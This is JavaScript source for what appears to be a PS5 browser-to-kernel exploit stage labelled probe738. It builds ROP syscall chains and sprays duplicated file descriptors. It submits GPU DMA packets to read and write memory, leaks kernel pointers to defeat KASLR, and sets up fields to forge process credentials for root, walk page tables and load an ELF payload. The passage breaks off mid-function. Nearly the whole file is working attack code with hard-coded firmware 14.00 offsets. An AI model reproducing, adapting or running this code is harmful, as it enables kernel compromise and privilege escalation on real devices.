// probe738 — XHR binary fetch retry with error diagnostics; same 256KB 16-chunk image.
// Tries sync XMLHttpRequest responseType=arraybuffer then sync text with x-user-defined charset; logs elfErr; embedded fallback.
// Tests whether binary ELF can be fetched over local HTTP in map handler, needed for large real ELF payloads.
const P738_ROUNDS = 90;
globalThis.POC_ROUNDS = P738_ROUNDS;
globalThis.POC_QUIET = false;

const P738_P = 0x600D00000;
const P738_P2 = 0x601200000;
const P738_DST = 0x600010000;
const P738_CMD = 0x600000000;
const P738_SRC = 0x601700000;
const P738_PAGES = 256;
const P738_SZ = 0x4000;
const P738_COPY = P738_SRC + 0x14000; // page in next 64KB GPU chunk, offset 0x4000
const P738_SRC_LEN = 0x15000; // covers SRC 0x4000 + gap + P738_COPY page
const P738_BIG_VA = 0x602000000;
const P738_BIG_LEN = 0x2000000;
const P738_VPLEN = P738_PAGES * P738_SZ; // 0x400000
const P738_DST_LEN = 3 * P738_VPLEN; // 0xC00000
const P738_PROT_R = 1;
const P738_PROT_W = 2;
const P738_PROT_GPU_R = 0x10;
const P738_PROT_GPU_W = 0x20;
const P738_MAP_PRIVATE = 0x2;
const P738_MAP_FIXED = 0x10;
const P738_MAP_ANON = 0x1000;
const P738_SHMT = 0x202;
const P738_SHMBIG = 0x200000;
const P738_GC_SUBMIT = 0xc0108102;
const P738_PAT = 0x4141414141414141n;
const P738_PRE_TOTAL = 4000;
const P738_POST_TOTAL = 4220;
const P738_TOTAL_DUPS = P738_PRE_TOTAL + P738_POST_TOTAL; // 8220
const P738_CLOSE_PER_ROUND = 690;
const P738_FAKE_FLAGS = 0x1234567b;
const P738_MAGIC = 0x1122334455667788n;
const P738_ELF_LEN = 6920;
// Offline-resolved 14.00 PS5 NID exports: name -> [0=libkernel_web / 1=libSceLibcInternal, RVA]
// NIDs (verified from dump/libkernel_web.sprx and dump/libSceLibcInternal.sprx):
// sceKernelSendNotificationRequest=zl7hupSO0C0 getpid=HoLVWNanBBc malloc=gQX+4GDQjpM free=tIhsqj0qsFE
// memset=8zTFvBIAIN8 memcpy=Q3VBxCXhUHs strlen=j4ViWNHEgww strerror=RIa6GnWp+iU
const P738_SYMS = {
  sceKernelSendNotificationRequest: [0, 0x49a0],
  getpid: [0, 0x1ba50],
  malloc: [1, 0x4ee0],
  free: [1, 0x4ef0],
  memset: [1, 0x14850],
  memcpy: [1, 0x3e80],
  strlen: [1, 0x4800],
  strerror: [1, 0x7b5a0]
};
const P738_JX_SIZE = 0x40000;
const P738_IMG_SIZE = 0x40000;
const P738_CHUNK = 0x4000;
const P738_CHUNKS = P738_IMG_SIZE / P738_CHUNK; // 16
const P738_LOOP_SUM = 500500n;
const P738_RET_HOME = 0x484f4d45n;
const P738_RELOC_VAL = 0x12345679n;
const P738_RUNLEN = 44;
const P738_PROBE_PITCH = 40;
const P738_FAKE_REFCOUNT = 0x10;
const P738_FAKE_OFF = 0x100;
const P738_FAKE_OFF2 = 0x200;
const P738_FAKE_OFF3 = 0x300;
const P738_FAKE_OFF4 = 0x400;
const P738_FAKE_OFF5 = 0x500;
const P738_FAKE_OFF6 = 0x600;
const P738_FAKE_OFF7 = 0x700;
const P738_FAKE_OFF8 = 0x800;
const P738_FAKE_OFF9 = 0xa00;
const P738_FAKE_OFF10 = 0xb00;
const P738_WRITE32_OFF = 0x900;
const P738_FAKE_OFF11 = 0xc00;
const P738_FAKE_OFF12 = 0xd00;
const P738_FAKE_OFF13 = 0xe00;
const P738_FAKE_OFF14 = 0xf00;
const P738_FAKE_OFF15 = 0x1000;
const P738_FAKE_OFF16 = 0x1100;
const P738_FAKE_OPS = 0x1200;
const P738_FAKE_OFF17 = 0x1300;
const P738_FAKE_OFF18 = 0x1400;
const P738_FAKE_OFF19 = 0x1500;
const P738_FAKE_OFF20 = 0x1600;
const P738_FAKE_OFF21 = 0x1700;
const P738_FAKE_OFF22 = 0x1800;
const P738_SCRATCH_OFF = 0x1f00;
const P738_WRITE_OFF = 0x80;
const P738_WRITE_MODE = 0x1ab;
const P738_SIG = { STACK_CHK: 0xffffffff83b5c310n, RET1: 0xffffffff80d08650n, RET2: 0xffffffff809e3db7n, LOCKCLS: 0xffffffff8277d910n };
const P738_SHMOPS = 0xffffffff8277fc98n;
const P738_MNT_PATH = '/user/system/webkit/webbrowser/p738m';
const P738_MP4_PATH = '/user/system/webkit/webbrowser/p738m/mp4/dump';
const P738_DEVSTAT_PATH = '/user/system/webkit/webbrowser/p738m/devstat';
const P738_DMEMCNT_PATH = '/user/system/webkit/webbrowser/p738m/dmem/cnt0';
const P738_DECID_PATH = '/user/system/webkit/webbrowser/p738m/decid';
const P738_MP4DECID_PATH = '/user/system/webkit/webbrowser/p738m/mp4/dump_for_decid';

let p738 = {};
function p738M(n) {
  const p = malloc(n);
  for (let i = 0; i < n; i++) write8(p + i, 0);
  return p;
}
function p738Str(s) {
  const p = p738M(s.length + 1);
  for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
  write8(p + s.length, 0);
  return p;
}
function p738Sync(tag, data) { try { send_beacon_sync(tag, data); } catch (e) {} }
function p738U32(bytes, off) {
  return (bytes[off] | (bytes[off + 1] << 8) | (bytes[off + 2] << 16) | (bytes[off + 3] << 24)) >>> 0;
}
function p738U64(bytes, off) {
  let x = 0n;
  for (let i = 7; i >= 0; i--) x = (x << 8n) | BigInt(bytes[off + i] & 0xff);
  return x;
}
function p738PutU32(bytes, off, value) {
  let x = BigInt.asUintN(32, BigInt(value));
  for (let i = 0; i < 4; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p738PutU64(bytes, off, value) {
  let x = BigInt.asUintN(64, value);
  for (let i = 0; i < 8; i++) { bytes[off + i] = Number(x & 0xffn); x >>= 8n; }
}
function p738Sha1(msg) {
  function rotl(x, n) { return ((x << n) | (x >>> (32 - n))) >>> 0; }
  const ml = msg.length;
  const total = ((ml + 1 + 8 + 63) >> 6) << 6;
  const buf = new Uint8Array(total);
  for (let i = 0; i < ml; i++) buf[i] = msg[i] & 0xff;
  buf[ml] = 0x80;
  const bits = ml * 8;
  buf[total - 4] = (bits >>> 24) & 0xff;
  buf[total - 3] = (bits >>> 16) & 0xff;
  buf[total - 2] = (bits >>> 8) & 0xff;
  buf[total - 1] = bits & 0xff;
  let h0 = 0x67452301, h1 = 0xefcdab89, h2 = 0x98badcfe, h3 = 0x10325476, h4 = 0xc3d2e1f0;
  const w = new Uint32Array(80);
  for (let off = 0; off < total; off += 64) {
    for (let i = 0; i < 16; i++) {
      const j = off + i * 4;
      w[i] = ((buf[j] << 24) | (buf[j + 1] << 16) | (buf[j + 2] << 8) | buf[j + 3]) >>> 0;
    }
    for (let i = 16; i < 80; i++) w[i] = rotl(w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16], 1);
    let a = h0, b = h1, c = h2, d = h3, e = h4;
    for (let i = 0; i < 80; i++) {
      let f, k;
      if (i < 20) { f = (b & c) | ((~b) & d); k = 0x5a827999; }
      else if (i < 40) { f = b ^ c ^ d; k = 0x6ed9eba1; }
      else if (i < 60) { f = (b & c) | (b & d) | (c & d); k = 0x8f1bbcdc; }
      else { f = b ^ c ^ d; k = 0xca62c1d6; }
      const temp = (rotl(a, 5) + f + e + k + w[i]) >>> 0;
      e = d; d = c; c = rotl(b, 30); b = a; a = temp;
    }
    h0 = (h0 + a) >>> 0; h1 = (h1 + b) >>> 0; h2 = (h2 + c) >>> 0; h3 = (h3 + d) >>> 0; h4 = (h4 + e) >>> 0;
  }
  const out = new Uint8Array(20);
  const hs = [h0, h1, h2, h3, h4];
  for (let i = 0; i < 5; i++) { out[i * 4] = (hs[i] >>> 24) & 0xff; out[i * 4 + 1] = (hs[i] >>> 16) & 0xff; out[i * 4 + 2] = (hs[i] >>> 8) & 0xff; out[i * 4 + 3] = hs[i] & 0xff; }
  return out;
}
const P738_NID_KEY = [0x51,0x8d,0x64,0xa6,0x35,0xde,0xd8,0xc1,0xe6,0xb0,0x39,0xb1,0xc3,0xe5,0x52,0x30];
const P738_NID_B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+-';
function p738Nid(name) {
  const msg = [];
  for (let i = 0; i < name.length; i++) msg.push(name.charCodeAt(i) & 0xff);
  for (let i = 0; i < P738_NID_KEY.length; i++) msg.push(P738_NID_KEY[i]);
  const sha = p738Sha1(msg);
  const d = new Uint8Array(8);
  for (let i = 0; i < 8; i++) d[i] = sha[7 - i];
  let out = '';
  for (let i = 0; i < 9; i += 3) {
    const a = d[i] || 0, b = d[i + 1] || 0, c = d[i + 2] || 0;
    const x = (a << 16) | (b << 8) | c;
    out += P738_NID_B64[(x >>> 18) & 63] + P738_NID_B64[(x >>> 12) & 63] + P738_NID_B64[(x >>> 6) & 63] + P738_NID_B64[x & 63];
  }
  return out.slice(0, 11);
}
function p738ElfHash(name) {
  let h = 0;
  for (let i = 0; i < name.length; i++) {
    h = ((h << 4) + name.charCodeAt(i)) >>> 0;
    const g = h & 0xf0000000;
    h = (h ^ (g >>> 24)) >>> 0;
    h = (h & (~g)) >>> 0;
  }
  return h >>> 0;
}
function p738LibResolver(base) {
  const eh = read_memory(base, 0x40, 'P738EH');
  if (eh[0] !== 0x7f || eh[1] !== 0x45 || eh[2] !== 0x4c || eh[3] !== 0x46) throw new Error('ELF');
  const phoff = Number(p738U64(eh, 0x20));
  const phentsize = eh[0x36] | (eh[0x37] << 8);
  const phnum = eh[0x38] | (eh[0x39] << 8);
  if (!phoff || !phentsize || !phnum || phnum > 64) throw new Error('PH');
  let dyn = -1, dynsz = 0;
  for (let i = 0; i < phnum; i++) {
    const ph = read_memory(base + phoff + i * phentsize, 0x38, 'P738PH');
    if (p738U32(ph, 0) === 2) {
      let dv = Number(p738U64(ph, 0x10));
      dynsz = Number(p738U64(ph, 0x28));
      if (dv >= base) dv -= base;
      dyn = dv; break;
    }
  }
  if (dyn < 0 || dynsz < 16) throw new Error('DYN');
  const count = Math.min(Math.floor(dynsz / 16), 0x200);
  const de = read_memory(base + dyn, count * 16, 'P738DYN');
  let hash = 0, strtab = 0, symtab = 0, strsz = 0, syment = 24;
  for (let i = 0; i < count; i++) {
    const tag = Number(p738U64(de, i * 16));
    const val = Number(p738U64(de, i * 16 + 8));
    if (tag === 0) break;
    if (tag === 4) hash = val;
    else if (tag === 5) strtab = val;
    else if (tag === 6) symtab = val;
    else if (tag === 10) strsz = val;
    else if (tag === 11) syment = val;
  }
  if (!hash || !symtab || !strtab || !strsz || syment < 24) throw new Error('TAGS');
  if (hash >= base) hash -= base;
  if (symtab >= base) symtab -= base;
  if (strtab >= base) strtab -= base;
  const head = read_memory(base + hash, 8, 'P738HH');
  const nbucket = p738U32(head, 0), nchain = p738U32(head, 4);
  if (!nbucket || !nchain || nbucket > 0x10000 || nchain > 0x200000) throw new Error('HASH');
  const tabLen = 8 + nbucket * 4 + nchain * 4;
  if (tabLen > 0x10000) throw new Error('HASHSZ');
  const chainOff = 8 + nbucket * 4;
  const table = read_memory(base + hash, tabLen, 'P738HTAB');
  const lookup = (name) => {
    const nid = p738Nid(name);
    const h = p738ElfHash(nid);
    let idx = p738U32(table, 8 + (h % nbucket) * 4);
    for (let guard = 0; guard < 64 && idx > 0 && idx < nchain; guard++) {
      const sym = read_memory(base + symtab + idx * syment, 24, 'P738SYM');
      const st_name = p738U32(sym, 0);
      const st_info = sym[4];
      const st_shndx = sym[6] | (sym[7] << 8);
      const st_value = Number(p738U64(sym, 8));
      if (st_name && st_name + 11 <= strsz) {
        const sb = read_memory(base + strtab + st_name, 12, 'P738STR');
        let sn = '';
        for (let k = 0; k < 11; k++) sn += String.fromCharCode(sb[k]);
        if (sn === nid && st_shndx !== 0 && (st_info & 0x30) !== 0) return base + st_value;
      }
      idx = p738U32(table, chainOff + idx * 4);
    }
    return 0;
  };
  return { base, lookup };
}
function p738BuildReadPm4(buf, srcBase, dstBase) {
  for (let i = 0; i < P738_PAGES; i++) {
    const o = i * 0x1c;
    const src = srcBase + i * P738_SZ;
    const dst = dstBase + i * P738_SZ;
    write32(buf + o + 0x00, 0xc0055002);
    write32(buf + o + 0x04, 0x8c00c000);
    write32(buf + o + 0x08, src & 0xffffffff); write32(buf + o + 0x0c, Math.floor(src / 0x100000000));
    write32(buf + o + 0x10, dst & 0xffffffff); write32(buf + o + 0x14, Math.floor(dst / 0x100000000));
    write32(buf + o + 0x18, P738_SZ);
  }
}
function p738BuildWritePm4(buf, src, dst) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, P738_SZ);
}
function p738BuildCopyPm4(buf, src, dst, len) {
  write32(buf + 0x00, 0xc0055002);
  write32(buf + 0x04, 0x8c00c000);
  write32(buf + 0x08, src & 0xffffffff); write32(buf + 0x0c, Math.floor(src / 0x100000000));
  write32(buf + 0x10, dst & 0xffffffff); write32(buf + 0x14, Math.floor(dst / 0x100000000));
  write32(buf + 0x18, len);
}
function p738DupRaw(t, fd, count) {
  const arr = [];
  for (let i = 0; i < count; i++) arr.push(t.pop_rax, 41, t.pop_rdi, fd, t.syscall_wrapper);
  return arr;
}
function p738Scan(addr, pages) {
  const res = {pat:0, zero:0, kptr:0, other:0, pages:'', cap4k:[], cap8k:[], cap16k:[], tails:[], ptrs:[]};
  let b;
  try { b = read_buffer(addr, pages * P738_SZ); } catch (e) { res.err = String(e); return res; }
  let ps = [];
  for (let pg = 0; pg < pages; pg++) {
    const base = pg * P738_SZ;
    let pp = 0, pz = 0, pk = 0, po = 0;
    let tail8 = null;
    const cap = p738U32(b, base);
    if (cap === 0x1000) res.cap4k.push(pg);
    if (cap === 0x2000) res.cap8k.push(pg);
    if (cap === 0x4000) res.cap16k.push(pg);
    for (let oo = 0; oo < P738_SZ; oo += 8) {
      const x = p738U64(b, base + oo);
      if (x === P738_PAT) pp++;
      else if (x === 0n) pz++;
      else if (x >= 0x800000000n) { pk++; res.kptr++; }
      else { po++; res.other++; }
      if (x !== 0n && (x & 0x3fffn) === 0n && x >= 0xffff800000000000n && x < 0xffffffff00000000n) {
        if (res.ptrs.length < 20) res.ptrs.push(`p${pg}+0x${oo.toString(16)}=0x${x.toString(16)}`);
        if (oo === 8) tail8 = x;
      }
    }
    if (tail8 !== null && pz >= 2040 && tail8 >= 0xffffff8000000000n && tail8 < 0xffffffc000000000n && res.tails.length < 10) res.tails.push({pg, off:8, val:tail8.toString(16), big:tail8, zero:pz});
    res.pat += pp; res.zero += pz;
    let tag = '.';
    if (pp === P738_SZ / 8) tag = 'A';
    else if (pz === P738_SZ / 8) tag = 'Z';
    else if (pk > 0) tag = 'K';
    else if (po > 0) tag = 'O';
    ps.push(tag);
  }
  res.pages = ps.join('');
  res.b = b;
  return res;
}

function p738FindTablePage(c2, q) {
  const PAY0 = 0x20007ffffffffffn, PAY1 = 0x4000000001fffffn;
  let best = null;
  for (let pg = 0; pg < P738_PAGES; pg++) {
    const base = pg * P738_SZ;
    let phase = -1;
    for (let off = 0; off + 0x18 <= 0x2000; off += 8) {
      if (p738U64(c2.b, base + off + 8) === PAY0 && p738U64(c2.b, base + off + 0x10) === PAY1) { phase = off % 0x30; break; }
    }
    if (phase < 0) continue;
    const counts = new Map(); let total = 0;
    for (let off = phase; off + 0x30 <= P738_SZ; off += 0x30) {
      const q8 = p738U64(c2.b, base + off + 8), q10 = p738U64(c2.b, base + off + 0x10), fp = p738U64(c2.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp > 0x1000n && fp < 0xffffffffffffffffn) {
        const key = fp.toString();
        counts.set(key, (counts.get(key) || 0) + 1); total++;
      }
    }
    if (total < 30) continue;
    let bestfp = '0', bestcount = 0;
    for (const [k, v] of counts) if (v > bestcount) { bestfp = k; bestcount = v; }
    if (bestcount < 30) continue;
    let s = -1;
    for (let off = phase; off + 0x30 <= P738_SZ; off += 0x30) {
      const q8 = p738U64(c2.b, base + off + 8), q10 = p738U64(c2.b, base + off + 0x10), fp = p738U64(c2.b, base + off);
      if (q8 === PAY0 && q10 === PAY1 && fp.toString() === bestfp) { s = off; break; }
    }
    if (s < 0) continue;
    const cands = [];
    const seen = new Set();
    const pushFd = (fd) => {
      if (fd >= q.firstDup && fd <= q.lastDup && fd < 16384 && !seen.has(fd)) { seen.add(fd); cands.push(fd); }
    };
    for (let k = 0; k < 49; k++) {
      const num = k * 0x4000 + s - 8;
      if (num >= 0 && (num % 0x30) === 0) pushFd(num / 0x30);
    }
    if (cands.length === 0) continue;
    const cand = { pg, s, fp: bestfp, count: bestcount, total, cands };
    if (!best || cand.count > best.count) best = cand;
  }
  return best;
}

function p738FindSlide(buf, len) {
  const known = [P738_SIG.STACK_CHK, P738_SIG.RET1, P738_SIG.RET2, P738_SIG.LOCKCLS];
  const counts = new Map();
  const samples = [];
  const n = Math.min(len, 0x400);
  for (let off = 0; off + 8 <= n; off += 8) {
    const x = p738U64(buf, off);
    if (x >= 0xffffffff80000000n && x < 0xffffffffffffffffn) {
      if (samples.length < 12) samples.push(`0x${off.toString(16)}=0x${x.toString(16)}`);
      for (const u of known) {
        if (x > u) {
          const d = x - u;
          if (d > 0n && d < 0x80000000n) {
            const key = d.toString();
            counts.set(key, (counts.get(key) || 0) + 1);
          }
        }
      }
    }
  }
  let best = 0n, bestc = 0;
  for (const [k, v] of counts) {
    if (v > bestc) { bestc = v; best = BigInt(k); }
  }
  return { slide: best, count: bestc, samples };
}

function poc_prepare() {
  const q = {};
  q.gcPath = p738Str('/dev/gc');
  q.zeroPath = p738Str('/dev/zero');
  q.pat = p738M(P738_SZ);
  for (let o = 0; o < P738_SZ; o += 8) write64(q.pat + o, P738_PAT);
  q.srcBuf = p738M(P738_SZ);
  q.sPage = p738M(0x1000);
  q.pm4GW = p738M(0x40);
  q.pm4 = p738M(0x2000);
  q.pm4P2 = p738M(0x2000);
  q.pm4W24 = p738M(0x40);
  q.pm4WB = p738M(0x40);
  q.pm4R = p738M(0x40);
  q.msg = p738M(0x200);
  q.reply = p738M(0x400);
  q.opt = p738M(0x10);
  q.ts = p738M(0x10);
  q.out1 = p738M(0x10);
  q.out2 = p738M(0x10);
  q.out3 = p738M(0x10);
  q.out4 = p738M(0x10);
  q.out5 = p738M(0x10);
  q.out6 = p738M(0x10);
  q.out7 = p738M(0x10);
  q.out8 = p738M(0x10);
  q.out9 = p738M(0x10);
  q.out10 = p738M(0x10);
  q.out11 = p738M(0x10);
  q.drOut = p738M(0x100);
  for (let i = 0; i < 0x100; i++) write8(q.drOut + i, 0);
  q.authBuf = p738M(0x88 * 5);
  for (let i = 0; i < 0x88 * 5; i++) write8(q.authBuf + i, 0);
  p738 = q;
  p738BuildReadPm4(q.pm4, P738_P, P738_DST);
  p738BuildReadPm4(q.pm4P2, P738_P2, P738_DST + 2 * P738_VPLEN);
  p738BuildCopyPm4(q.pm4GW, P738_SRC, P738_COPY, 0x1000);
  for (let i = 0; i < 0x200; i++) write8(q.msg + i, 0xaa);
  for (let i = 0; i < 0x98; i++) write8(q.msg + i, 0);
  write32(q.opt, 5);
  write64(q.ts, 0n); write64(q.ts + 8, 10000000n);
  write16(q.msg + 0, 0x1f0);
  write8(q.msg + 2, 5);
  write8(q.msg + 3, 4);
  write32(q.msg + 12, 0x41);
  write32(q.msg + 20, 0x1234);
  write8(q.msg + 0x98, 0x58);
  write8(q.msg + 0x99, 2);
  write32(q.msg + 0x9c, 0x0100007f);
  write8(q.msg + 0xf0, 0xff);
  write8(q.msg + 0xf1, 28);
  for (let k = 0; k < 14; k++) write64(q.msg + 0xf8 + k * 8, 0xdead00000000n + BigInt(k));
  q.sleep50 = p738M(16); write64(q.sleep50, 0n); write64(q.sleep50 + 8, 50000000n);
  q.sv = p738M(8);
  q.submitBuf = p738M(0x10);
  q.ibRec = p738M(0x10);
  q.submitBufW = p738M(0x10);
  q.ibRecW = p738M(0x10);
  write32(q.ibRec + 0, 0xc0023f00);
  write32(q.ibRec + 4, P738_CMD & 0xffffffff);
  write32(q.ibRec + 8, Math.floor(P738_CMD / 0x100000000));
  write32(q.ibRec + 12, P738_PAGES * 7);
  write32(q.submitBuf + 0, 0);
  write32(q.submitBuf + 4, 1);
  write64(q.submitBuf + 8, BigInt(q.ibRec));
  write32(q.ibRecW + 0, 0xc0023f00);
  write32(q.ibRecW + 4, P738_CMD & 0xffffffff);
  write32(q.ibRecW + 8, Math.floor(P738_CMD / 0x100000000));
  write32(q.ibRecW + 12, 7);
  write32(q.submitBufW + 0, 0);
  write32(q.submitBufW + 4, 1);
  write64(q.submitBufW + 8, BigInt(q.ibRecW));
  q.gcFd = -1; q.shmFd = -1; q.shm2Fd = -1; q.xferFd = -1; q.sv0 = -1; q.sv1 = -1; q.zeroFd = -1; q.rtmFd = -1;
  q.firstDup = -1; q.lastDup = -1; q.preEndFd = -1;
  q.stop = false; q.leak = 'n/a'; q.leakCand = [];
  q.exploitReady = false; q.p24pg = -1; q.p24FromC2 = false; q.tbBpg = -1; q.tbOff = -1; q.tbFp = '0'; q.tbCount = 0; q.candFds = []; q.hitFd = -1; q.fakeK = 0n; q.wantFake = -1; q.kBase = 0n; q.slide = 0n; q.slideCount = 0; q.readSafe = false; q.expRead = -1;
  q.pageBOrig = null; q.pageBMod = null; q.origFp = 0n; q.origFp2 = 0n; q.fakeK2 = 0n; q.wrTarget = 0n; q.expWrite = 0; q.wrPair = false; q.fchmodRet = -1; q.wrGot = -1; q.writeOk = false; q.twentyTwo = false; q.cred = 0n; q.credLo = -1; q.credHi = -1; q.credOk = false; q.credRef = -1; q.credUid = -1; q.credRuid = -1; q.credSvuid = -1; q.credGid = -1; q.rootOk = false; q.seteuidRet = -1; q.uid1v = -1; q.euid1v = -1; q.setuidRet = -1; q.setgidRet = -1; q.uid2v = -1; q.euid2v = -1; q.gid2v = -1; q.egid2v = -1; q.credFchmodRet = -1; q.gidFchmodRet = -1; q.gid1v = -1; q.egid1v = -1; q.uidR = -1; q.euidR = -1; q.gidR = -1; q.egidR = -1; q.uidR2 = -1; q.euidR2 = -1; q.gidR2 = -1; q.egidR2 = -1; q.twentyTwo = false; q.wr32 = 0n; q.fchownRet = -1; q.fchownZeroRet = -1; q.w0 = -1; q.w1 = -1; q.wz0 = -1; q.wz1 = -1; q.wOk = false; q.wzOk = false; q.crossVal = -1; q.capsLo = -1; q.capsHi = -1; q.preCred = -1; q.cross67 = -1; q.fakeOps = 0n; q.fchmodAltRet = -1; q.capHiAfter = -1; q.fchmodUidRet = -1; q.fchmodCapRet = -1; q.seteuidBackRet = -1; q.uidC = -1; q.euidC = -1; q.capSet = false; q.twentyTwo = false; q.altUidRet = -1; q.svuid48Ret = -1; q.cap62Ret = -1; q.capHiSet = -1; q.origFlag = -1; q.origCnt = -1; q.flagPre = -1; q.cntPre = -1; q.fl0 = -1; q.fchownFlagRet = -1; q.flagPost = -1; q.cntPost = -1; q.fl1 = -1; q.restoreRet = -1; q.flag2 = -1; q.cnt2 = -1; q.fl2 = -1; q.restoredOk = false; q.newFoLow = -1; q.origFoLow = -1; q.origFoHigh = -1; q.foLow0 = -1; q.foHigh0 = -1; q.fchownChmodRet = -1; q.foLow1 = -1; q.foHigh1 = -1; q.fchmodGlobalRet = -1; q.scr0 = -1; q.chmodOk = false; q.restLo = -1; q.restHi = -1; q.newFilePtr = 0n; q.openNewRet = -1; q.closeQRet = -1; q.newFpOk = false; q.actCred = 0n; q.actLo = -1; q.actHi = -1; q.actOk = false; q.rdUid0 = -1; q.rdRuid0 = -1; q.setUidRet = -1; q.rdUid1 = -1; q.rdRuid1 = -1; q.uidA = -1; q.euidA = -1; q.restoreUidRet = -1; q.rdUid2 = -1; q.uidB = -1; q.euidB = -1; q.credEditOk = false; q.auth0 = 0n; q.auth1 = 0n; q.auth2 = 0n; q.auth3 = 0n; q.auth4 = 0n; q.caps0 = 0n; q.caps3 = 0n; q.caps4 = 0n; q.appBefore = -1; q.appAfter07 = -1; q.appRcmgr = -1; q.appRestored = -1; q.setAuth07Ret = -1; q.setAuthRcmgrRet = -1; q.setCapsRet = -1; q.restoreAuthRet = -1; q.restoreCapsRet = -1; q.credForgeOk = false; q.mntPath = 0; q.fstypePath = 0; q.fstypeKey = 0; q.fspathKey = 0; q.iov = 0; q.mp4Path = 0; q.devstatPath = 0; q.dmemcntPath = 0; q.decidPath = 0; q.mp4decidPath = 0; q.nmountRet = -1; q.dmemcntA = -1; q.mkdirRet = -1; q.mountRet = -1; q.mp4A = -1; q.mp4B = -1; q.devstatA = -1; q.devstatB = -1; q.decidC = -1; q.mp4decidC = -1; q.mountErrno = -1;
  q.closeEnabled = false; q.cleanupCur = 0; q.cleanupEnd = -1;
  q.cleanupStartUsed = 0; q.cleanupN = 0;
  q.pid = 0; q.phase = 'init'; q.lastPhase = ''; q.slotOffs = []; q.dbgS = 0n;
  q.dmapBase = 0n; q.pidHash = 0n; q.pidMask = 0n; q.dmap1 = 0; q.dmap2 = 0;
  q.bucketAddr = 0n; q.curProc = 0n; q.procTries = 0; q.vmspace = 0n; q.pmap = 0n; q.pml4 = 0n;
  q.pml4e = 0n; q.pdpte = 0n; q.pde = 0n; q.pte = 0n; q.physByte = 0n; q.dmapAlias = 0n;
  q.idx = { pml4: 0, pdpt: 0, pd: 0, pt: 0 };
  q.walkStep = 'idle'; q.dynAddr = 0n; q.pageOk = false; q.aliasOk = false;
  q.flagsPre = []; q.flagsNew = []; q.flagsPost = []; q.writeRet = []; q.verifyOk = false; q.dbgRootFinal = false;
  q.lastPostRaw = [];
  q.walkLabel = ''; q.walkVA = 0n; q.pteSAddr = 0n; q.pteSVal = 0n; q.pteSLevel = 0;
  q.aliasLeafVal = 0n; q.aliasLeafAddr = 0n; q.aliasLeafLevel = 0; q.aliasLeafPhys = 0n;
  q.ptePageLeafVal = 0n; q.ptePageLeafAddr = 0n; q.ptePageLevel = 0; q.ptePagePhys = 0n;
  q.probeFdRet = []; q.testVA = 0n; q.testAlias = 0n; q.testLeafVal = 0n; q.testLeafAddr = 0n; q.testLevel = 0; q.testRead = -1; q.testOk = false;
  q.copyPTEAddr = 0n; q.copyLeafVal = 0n; q.copyPhys = 0n; q.copyOk = false; q.pageCopyOk = false;
  q.newPteTest = 0n; q.newPteS = 0n; q.newPteGpu = 0n; q.gpuMapRet = -1; q.gpuDirectOk = false; q.thrashTries = 0; q.remapRet = []; q.copyPTEValRead = 0n;
  q.vstep = ''; q.vmid = 0; q.vmidRec = 0n; q.vmidRoot = 0n; q.vmidLeafAddr = 0n; q.vmidLeafVal = 0n; q.vmidNewLeaf = 0n; q.vmidPatchRet = -1; q.vmRootEnt = 0n; q.vmPdpEnt = 0n; q.vmPdEnt = 0n;
  q.jitDone = false; q.liveCred = 0n; q.liveCredLo = -1; q.liveCredHi = -1; q.liveCredOk = false;
  q.jitC1Lo = -1; q.jitC1Hi = -1; q.jitA80 = -1; q.jitA84 = -1; q.jitA88 = -1; q.jitA82raw = -1; q.jitReadOk = false;
  q.jitC1LoBack = -1; q.jitC1HiBack = -1; q.jitA82Back = -1; q.jitW1 = -1; q.jitW2 = -1; q.jitBitsOk = false;
  q.jxStep = 'idle'; q.jxExecFd = -1; q.jxWriteFd = -1; q.jxRxAddr = -1; q.jxRwAddr = -1; q.jxEax = -2; q.jxOk = false; q.jxWrote = false; q.jxCopied = false;
  q.jxMem = 0n; q.jxMemOk = false; q.jxRet = 0n; q.jxRetOk = false; q.jxPidOk = false; q.jxFunc = 0; q.notifyPtr = 0; q.notifyPrep = false; q.jxNotifyOk = false;
  q.ctxPtr = 0; q.ctxPrep = false; q.jxEntry = 0; q.jxSumOk = false;
  q.elfOk = false; q.elfMagic = 0; q.elfEntry = 0; q.elfPhnum = 0; q.elfPfilesz = 0; q.elfLoads = 0; q.elfRela = 0; q.elfSym = 0; q.elfUnresolved = 0; q.elfOther = 0; q.jxRelocOk = false; q.jxErrnoOk = false; q.elfType = 0;
  q.jxImg = null; q.jxChunk = 0; q.jxTrunc = -1; q.jxChunksOk = 0; q.elfSrc = ''; q.elfLen = 0; q.elfErr = '';
  q.resOk = false; q.resMode = ''; q.resErr = ''; q.resCount = 0; q.resKBase = 0; q.resCBase = 0; q.resAligned = false; q.resNotifyMatch = false; q.resStrerrorMatch = false;
  q.jxMallocOk = false; q.jxStrlenOk = false;
  p738 = q;
  globalThis.PROBE_OUTPUTS = [];
  p738Sync('P738#', `rounds=${P738_ROUNDS}|pages=${P738_PAGES}|dups=${P738_TOTAL_DUPS}|pre=${P738_PRE_TOTAL}|post=${P738_POST_TOTAL}|fakeOff=0x${P738_FAKE_OFF.toString(16)}`);
}

function p738S(rax, args, tag) { return { rax, address: native_context.targets.syscall_wrapper, args, tag }; }
function p738E(tag) { return { address: native_context.targets.errno_fn, args: [], tag: tag || 'errno' }; }
function p738ReadErrno(v, q) {
  try {
    const epBig = v[q.ridx['errno']];
    if (epBig === undefined || epBig === null) return -1;
    const ep = Number(epBig & 0xffffffffn) + Number((epBig >> 32n) & 0xffffffffn) * 4294967296;
    const eb = read_memory(ep, 4, 'P738ERR');
    return p738U32(eb, 0);
  } catch (e) { return -1; }
}
function p738FgetflExpected(flags) {
  const f = flags >>> 0;
  return (((f - 1) >>> 0) + ((f >>> 18) & 1)) >>> 0;
}

function p738PushSrc(q, calls, ptr, tag) {
  calls.push(p738S(478, [q.xferFd, 0, 0], tag + 'Seek'));
  calls.push(p738S(4, [q.xferFd, ptr, P738_SZ], tag + 'W'));
